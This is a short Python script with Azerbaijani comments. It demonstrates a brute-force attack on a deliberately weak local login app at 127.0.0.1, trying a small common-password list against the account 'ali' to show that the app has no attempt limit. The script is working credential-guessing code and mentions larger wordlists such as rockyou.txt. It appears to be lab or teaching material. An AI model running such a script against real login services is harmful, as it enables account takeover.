# brute_force.py
# Brute-force NÜMAYİŞİ — yalnız öz lokal "ali" hesabına qarşı.
# Məqsəd: cəhd limiti OLMADIĞI üçün şifrəni avtomatik tapmağın mümkünlüyünü göstərmək.

import requests

URL = "http://127.0.0.1:5000/login"   # zəif tətbiqin login ünvanı
TARGET_USER = "ali"                    # şifrəsini tapmağa çalışdığımız hesab

# Kiçik şifrə siyahısı (real hücumda bunlar minlərlə olur, məs. rockyou.txt).
# "sunshine" qəsdən siyahıya daxil edilib ki, nümayiş tapsın.
passwords = [
    "123456", "password", "qwerty", "admin", "letmein",
    "welcome", "monkey", "dragon", "sunshine", "football",
]

print(f"[*] Hədəf istifadəçi: {TARGET_USER}")
print(f"[*] {len(passwords)} şifrə yoxlanılır...\n")

found = None
for i, pw in enumerate(passwords, start=1):
    # Hər şifrə ilə login formasını göndəririk
    r = requests.post(URL, data={"username": TARGET_USER, "password": pw})

    # "Xoş gəldin" cavabda görünürsə, şifrə düzgündür
    if "Xoş gəldin" in r.text:
        print(f"[{i}] {pw:<12} --> UĞUR! Şifrə tapıldı ✓")
        found = pw
        break
    else:
        print(f"[{i}] {pw:<12} --> uğursuz")

print()
if found:
    print(f"[+] '{TARGET_USER}' hesabının şifrəsi: {found}")
    print("[!] Heç bir maneə olmadı — sistemdə brute-force qoruması yoxdur.")
else:
    print("[-] Siyahıda düzgün şifrə tapılmadı.")
